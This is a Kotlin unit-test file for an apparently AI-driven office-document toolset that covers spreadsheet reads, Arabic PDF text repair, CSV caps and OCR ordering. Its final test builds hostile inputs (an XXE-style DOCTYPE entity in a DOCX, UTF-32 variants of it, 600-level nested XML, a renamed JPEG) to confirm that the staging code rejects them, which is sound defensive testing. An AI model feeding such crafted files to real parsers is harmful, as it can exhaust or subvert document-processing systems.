    fun p1_3_and_p2_4_officeReadEliminatesQuadruplicationEnforcesPaginationAndInspectStatsIsDistinct() {
        val ws = tempFolder.newFolder("office_compact_ws")
        val toolset = OfficeDocumentToolset(workspaceDirProvider = { ws })

        // Create 260x6 bilingual spreadsheet
        val rows = ArrayList<List<Any?>>(261)
        rows += listOf("ID", "المنتج", "الكمية", "السعر", "الإجمالي", "الحالة")
        for (i in 1..260) {
            rows += listOf("ITEM_$i", "بند_$i", i, 10 + (i % 50), "=C${i + 1}*D${i + 1}", if (i % 2 == 0) "Active" else "Hold")
        }
        val bigFile = File(ws, "big_260.xlsx")
        XlsxEngine.create(bigFile, listOf(XlsxSheetInput("Data", rows)))

        // Default office_read returns compact markdown ONLY (no rows/cells/csv duplication!)
        val compactCall = McpToolBridge.parseToolCalls(
            """<tool_call>{"name":"office_read","arguments":{"file":"big_260.xlsx","max_rows":200}}</tool_call>""",
        )[0]
        val compactOut = toolset.execute(compactCall)
        assertFalse(compactOut.isError)
        val compactJson = JSONObject(compactOut.textSummary)
        assertEquals("markdown", compactJson.getString("format"))
        assertTrue(compactJson.has("markdown"))
        assertFalse("Compact default must omit redundant rows", compactJson.has("rows"))
        assertFalse("Compact default must omit redundant cells", compactJson.has("cells"))
        assertFalse("Compact default must omit redundant csv", compactJson.has("csv"))
        assertTrue("Has more pages beyond 200 rows", compactJson.getBoolean("has_more"))
        assertTrue(compactJson.getString("next_range").startsWith("A201:"))

        // Compare payload size against format="full" -> massive reduction (>= 3.5x smaller!)
        val fullCall = McpToolBridge.parseToolCalls(
            """<tool_call>{"name":"office_read","arguments":{"file":"big_260.xlsx","max_rows":200,"format":"full"}}</tool_call>""",
        )[0]
        val fullBytes = toolset.execute(fullCall).textSummary.toByteArray(Charsets.UTF_8).size
        val compactBytes = compactOut.textSummary.toByteArray(Charsets.UTF_8).size
        assertTrue("Compact read ($compactBytes B) must be <= 26 KiB", compactBytes <= 26 * 1024)
        assertTrue("Compact ($compactBytes B) must slash >= 3.5x vs full ($fullBytes B)", fullBytes >= compactBytes * 3.5)

        // Explicit csv/rows/cells modes return ONLY their requested representation
        val csvJson = JSONObject(
            toolset.execute(
                McpToolBridge.parseToolCalls("""<tool_call>{"name":"office_read","arguments":{"file":"big_260.xlsx","max_rows":10,"format":"csv"}}</tool_call>""")[0],
            ).textSummary,
        )
        assertTrue(csvJson.has("csv"))
        assertFalse(csvJson.has("markdown") || csvJson.has("rows") || csvJson.has("cells"))

        // Requesting max_rows=500 is safely clamped to MAX_TOOL_READ_ROWS (200)
        val clampedJson = JSONObject(
            toolset.execute(
                McpToolBridge.parseToolCalls("""<tool_call>{"name":"office_read","arguments":{"file":"big_260.xlsx","max_rows":500}}</tool_call>""")[0],
            ).textSummary,
        )
        assertTrue(clampedJson.getInt("row_count") <= OfficeDocumentToolset.MAX_TOOL_READ_ROWS)

        // [P2-4] office_inspect mode="stats" returns genuine numeric statistics distinct from mode="outline"!
        val outlineJson = JSONObject(
            toolset.execute(
                McpToolBridge.parseToolCalls("""<tool_call>{"name":"office_inspect","arguments":{"file":"big_260.xlsx","mode":"outline"}}</tool_call>""")[0],
            ).textSummary,
        )
        val statsJson = JSONObject(
            toolset.execute(
                McpToolBridge.parseToolCalls("""<tool_call>{"name":"office_inspect","arguments":{"file":"big_260.xlsx","mode":"stats"}}</tool_call>""")[0],
            ).textSummary,
        )
        assertEquals("outline", outlineJson.getString("mode"))
        assertEquals("stats", statsJson.getString("mode"))
        assertTrue(outlineJson.has("outline"))
        assertFalse("stats payload must be distinct from outline", statsJson.has("outline"))
        assertEquals(261, statsJson.getInt("total_rows"))
        assertEquals(260, statsJson.getInt("formula_cells"))
        assertTrue(statsJson.getInt("numeric_cells") >= 780)
        val numSummary = statsJson.getJSONObject("numeric_summary")
        assertTrue(numSummary.getInt("count") >= 780)
        assertTrue(numSummary.getString("sum").toDouble() > 0.0)

        // Also verify DOCX & PPTX stats mode distinct from outline
        val docxFile = File(ws, "stats_doc.docx")
        DocxEngine.create(
            outFile = docxFile,
            title = "Stats Doc",
            paragraphs = listOf(DocxParagraphSpec("Intro", headingLevel = 1), DocxParagraphSpec("Bullet item", isBullet = true)),
            tables = listOf(DocxTableSpec(listOf(listOf("A", "B"), listOf("1", "2")))),
        )
        val docxStats = JSONObject(
            toolset.execute(
                McpToolBridge.parseToolCalls("""<tool_call>{"name":"office_inspect","arguments":{"file":"stats_doc.docx","mode":"stats"}}</tool_call>""")[0],
            ).textSummary,
        )
        assertEquals("stats", docxStats.getString("mode"))
        assertFalse(docxStats.has("outline"))
        assertEquals(2, docxStats.getInt("heading_count"))
        assertEquals(1, docxStats.getInt("list_item_count"))
        assertEquals(4, docxStats.getInt("table_cell_count"))

        val pptxFile = File(ws, "stats_deck.pptx")
        PptxEngine.create(
            outFile = pptxFile,
            title = "Stats Deck",
            slides = listOf(PptxSlideInput(title = "Slide One", bullets = listOf("Point A", "Point B"), notes = "Speaker notes here")),
        )
        val pptxStats = JSONObject(
            toolset.execute(
                McpToolBridge.parseToolCalls("""<tool_call>{"name":"office_inspect","arguments":{"file":"stats_deck.pptx","mode":"stats"}}</tool_call>""")[0],
            ).textSummary,
        )
        assertEquals("stats", pptxStats.getString("mode"))
        assertFalse(pptxStats.has("outline"))
        assertEquals(1, pptxStats.getInt("slides_with_notes"))
        assertEquals(3, pptxStats.getInt("notes_word_count"))
    }

    // =========================================================================
    // [P1-4], [P1-7], [P1-8], [P2-4] PDF Arabic Repair, CSV Warn & Deferred OCR
    // =========================================================================

    @Test
    fun p1_4_and_p2_4_pdfArabicLamAlefBiDiAndCrlfRepairPreservesAlreadyLogicalArabic() {
        // Real verbatim PDFium corruptions from Android 16 audit
        val corruptPdf = "سرعة فائقة على المعالج العصبي s/tok 42.5\r\n" +
            "واإلنجليزية ضمن معايير األداء الصارمة واآلن في االستخدام\r\n" +
            ".رمز التحقق العربي السري هو جاما : 1000-"
        val repaired = DocumentReader.normalizePdfExtractedText(corruptPdf)
        assertFalse("CRLF must be stripped to LF", repaired.contains("\r"))
        assertTrue("Reversed rate unit must repair to 42.5 tok/s: $repaired", repaired.contains("42.5 tok/s"))
        assertTrue("اإل -> الإ", repaired.contains("والإنجليزية"))
        assertTrue("األ -> الأ", repaired.contains("الأداء"))
        assertTrue("اآل -> الآ", repaired.contains("والآن"))
        assertTrue("اال -> الا", repaired.contains("الاستخدام"))
        assertTrue("Trailing hyphen Arabic code must repair to جاما-1000: $repaired", repaired.contains("جاما-1000"))

        // Already-logical Arabic MUST stay 100% unharmed (including real words like عالمة, إلى, ألف, آلة!)
        val alreadyLogical = "تقرير الأداء المالي والإنجليزية الآن في الاستخدام.\n" +
            "العالمة الدكتورة سلمى سافرت إلى ألمانيا بميزانية ألف ريال وآلة حاسبة.\n" +
            "السرعة 42.5 tok/s والرمز جاما-1000 على معالج Snapdragon 8 Elite."
        assertEquals(alreadyLogical, DocumentReader.normalizePdfExtractedText(alreadyLogical))
    }

    @Test
    fun p1_7_csvTruncationSurfacesExplicitNonEmptyWarningNoteAndRaisesCap() {
        assertTrue("CSV cap should be >= 1000 rows", DocumentReader.MAX_CSV_ROWS >= 1_000)

        // Exact cap (1000 rows) -> NO false truncation warning
        val exactCsv = buildString {
            appendLine("col1,col2")
            for (i in 1 until DocumentReader.MAX_CSV_ROWS) appendLine("r$i,$i")
        }
        val exactDoc = DocumentReader.parseTextBytes("exact.csv", exactCsv.toByteArray(Charsets.UTF_8))
        assertEquals(DocumentReader.MAX_CSV_ROWS, exactDoc.pageOrSectionCount)
        assertEquals("", exactDoc.warningNote)

        // Over cap (1,250 rows) -> capped cleanly with explicit non-empty warningNote!
        val largeCsv = buildString {
            appendLine("col1,col2")
            for (i in 1..1_249) appendLine("row_$i,$i")
        }
        val largeDoc = DocumentReader.parseTextBytes("large_1250.csv", largeCsv.toByteArray(Charsets.UTF_8))
        assertEquals(DocumentReader.MAX_CSV_ROWS, largeDoc.pageOrSectionCount)
        assertTrue("Truncated CSV must emit non-empty warningNote", largeDoc.warningNote.isNotBlank())
        assertTrue(largeDoc.warningNote.contains("${DocumentReader.MAX_CSV_ROWS}"))
        assertTrue(largeDoc.warningNote.contains("1250"))
    }

    @Test
    fun p1_8_scannedPdfDefersVisionBitmapRenderingUntilAfterWaraqaOcr() {
        var fallbackRenderCalls = 0
        val dummyImg = MediaAttachment(MediaAttachment.Kind.IMAGE, "p.1", listOf("data:image/jpeg;base64,AA"))

        // 1. Waraqa OCR succeeds -> fallback Vision bitmap renderer is NEVER invoked (0 wasted renders!)
        val ocrDoc = DocumentReader.assemblePdfDocument(
            displayName = "scanned_ar.pdf",
            totalPages = 4,
            extractedPageBlocks = emptyList(),
            extractedNonWsChars = 0,
            scannedCount = 4,
            scannedImages = emptyList(),
            runOfflineWaraqaOcr = {
                WaraqaDocumentResult(
                    pages = listOf(WaraqaDocumentPage(1, "نص عربي مستخرج بواسطة ورقة", 1, 120.0, "arm64_i8mm")),
                    markdown = "## ص 1 — Page 1\nنص عربي مستخرج بواسطة ورقة",
                    totalPdfPages = 4,
                    processedPages = 4,
                    truncatedByPageCap = false,
                    totalElapsedMs = 480.0,
                    backend = "arm64_i8mm",
                    available = true,
                )
            },
            renderFallbackScannedImages = {
                fallbackRenderCalls++
                listOf(dummyImg)
            },
        )
        assertEquals("Vision bitmap fallback MUST NOT run when Waraqa OCR succeeds", 0, fallbackRenderCalls)
        assertTrue(ocrDoc.scannedPageImages.isEmpty())
        assertTrue(ocrDoc.extractedText.contains("نص عربي مستخرج"))

        // 2. Waraqa OCR unavailable/null -> deferred Vision fallback runs cleanly once!
        val visionDoc = DocumentReader.assemblePdfDocument(
            displayName = "scanned_ar.pdf",
            totalPages = 4,
            extractedPageBlocks = emptyList(),
            extractedNonWsChars = 0,
            scannedCount = 4,
            scannedImages = emptyList(),
            runOfflineWaraqaOcr = { null },
            renderFallbackScannedImages = {
                fallbackRenderCalls++
                listOf(dummyImg)
            },
        )
        assertEquals("Vision bitmap fallback must run once when Waraqa OCR is unavailable", 1, fallbackRenderCalls)
        assertEquals(1, visionDoc.scannedPageImages.size)

        // 3. Source audit: extractPdfFromPfd checks WaraqaOcrService BEFORE renderDeferredScannedPdfPages
        val readerSrc = resolveAppFile("src/main/java/com/harmony/qwen4/data/DocumentReader.kt").readText()
        val pfdSection = readerSrc.substringAfter("private suspend fun extractPdfFromPfd(")
            .substringBefore("private suspend fun renderDeferredScannedPdfPages(")
        val waraqaIdx = pfdSection.indexOf("WaraqaOcrService.isAvailable(context)")
        val renderIdx = pfdSection.indexOf("renderDeferredScannedPdfPages(")
        assertTrue(waraqaIdx > 0 && renderIdx > waraqaIdx)
        assertFalse("Pass 1 must not eagerly call renderPdfPageToAttachment", pfdSection.contains("renderPdfPageToAttachment("))
    }

    // =========================================================================
    // [P1-6] & [P2-3] Staging Hardening, UTF-32 XXE & XML Nesting Depth Cap
    // =========================================================================

    @Test
    fun p1_6_and_p2_3_stagingRejectsZeroByteJpegXxeUtf32AndDeepNestedXml() {
        val ws = tempFolder.newFolder("stage_sec_ws")

        fun assertStageRejected(name: String, bytes: ByteArray) {
            try {
                OfficeDocumentToolset.stageInputStreamIntoWorkspace(ws, name, ByteArrayInputStream(bytes))
                fail("stageInputStreamIntoWorkspace MUST reject malicious/invalid '$name'")
            } catch (_: OfficeSecurityException) {
                // expected
            }
            assertFalse("Rejected file '$name' must not exist in workspace", File(ws, name).exists())
        }

        // 1. 0-byte .docx and .pptx
        assertStageRejected("adv_02_zero.docx", ByteArray(0))
        assertStageRejected("adv_03_zero.pptx", ByteArray(0))

        // 2. JPEG renamed to .docx (missing ZIP PK magic header)
        val fakeJpeg = byteArrayOf(0xFF.toByte(), 0xD8.toByte(), 0xFF.toByte(), 0xE0.toByte(), 0x00, 0x10, 'J'.code.toByte(), 'F'.code.toByte())
        assertStageRejected("adv_12_jpg_renamed.docx", fakeJpeg)

        // 3. Billion Laughs / XXE UTF-8 DOCX
        val validMinimalDocx = File(tempFolder.root, "seed.docx")
        DocxEngine.create(validMinimalDocx, title = "Seed")
        val seedEntries = OfficePackageSecurity.readZipSafely(validMinimalDocx)

        val xxeUtf8Xml = """<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol">]><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>&lol;</w:t></w:r></w:p></w:body></w:document>"""
        val xxeUtf8Zip = buildZipBytes(seedEntries + ("word/document.xml" to xxeUtf8Xml.toByteArray(Charsets.UTF_8)))
        assertStageRejected("adv_07_xxe_utf8.docx", xxeUtf8Zip)

        // 4. UTF-32LE & UTF-32BE (both with BOM and BOM-less!) XXE rejected in BOTH OfficePackageSecurity & OfficeDocumentExtractor & staging!
        for ((bigEndian, withBom) in listOf(false to true, true to true, false to false, true to false)) {
            val utf32XxeBytes = encodeUtf32(xxeUtf8Xml, bigEndian = bigEndian, includeBom = withBom)
            try {
                OfficePackageSecurity.parseXmlDomSafe(utf32XxeBytes)
                fail("OfficePackageSecurity.parseXmlDomSafe must reject UTF-32 XXE (be=$bigEndian, bom=$withBom)")
            } catch (e: OfficeSecurityException) {
                assertTrue(e.message.orEmpty().contains("XXE", ignoreCase = true))
            }
            try {
                OfficeDocumentExtractor.parseXmlSafe(utf32XxeBytes, DefaultHandler())
                fail("OfficeDocumentExtractor.parseXmlSafe must reject UTF-32 XXE (be=$bigEndian, bom=$withBom)")
            } catch (e: OfficeDocumentExtractor.UnsafeArchiveException) {
                assertTrue(e.message.orEmpty().contains("XXE", ignoreCase = true))
            }
            val utf32Zip = buildZipBytes(seedEntries + ("word/document.xml" to utf32XxeBytes))
            assertStageRejected("adv_09_utf32_${bigEndian}_${withBom}.docx", utf32Zip)
        }

        // 5. Deeply nested XML (> MAX_XML_DEPTH = 256, e.g. 600 levels) rejected cleanly in < 50ms!
        val deepDepth = 600
        val deepXml = buildString {
            append("<?xml version=\"1.0\" encoding=\"UTF-8\"?>")
            repeat(deepDepth) { append("<a>") }
            append("payload")
            repeat(deepDepth) { append("</a>") }
        }.toByteArray(Charsets.UTF_8)

        try {
            OfficePackageSecurity.parseXmlDomSafe(deepXml)
            fail("OfficePackageSecurity must enforce MAX_XML_DEPTH=${OfficePackageSecurity.MAX_XML_DEPTH}")
        } catch (e: OfficeSecurityException) {
            assertTrue(e.message.orEmpty().contains("depth", ignoreCase = true))
        }
        try {
            OfficeDocumentExtractor.parseXmlSafe(deepXml, DefaultHandler())
            fail("OfficeDocumentExtractor must enforce MAX_XML_DEPTH=${OfficeDocumentExtractor.MAX_XML_DEPTH}")
        } catch (e: OfficeDocumentExtractor.UnsafeArchiveException) {
            assertTrue(e.message.orEmpty().contains("depth", ignoreCase = true))
        }
        val deepDocxZip = buildZipBytes(seedEntries + ("word/document.xml" to deepXml))
        assertStageRejected("adv_08_deep_nested.docx", deepDocxZip)

        // 6. Valid DOCX stages cleanly!
        val stagedValid = OfficeDocumentToolset.stageInputStreamIntoWorkspace(
            ws,
            "clean_valid.docx",
            ByteArrayInputStream(validMinimalDocx.readBytes()),
        )
        assertTrue(stagedValid.isFile)
        assertTrue(OfficePackageSecurity.validateFile(stagedValid).ok)
    }
}
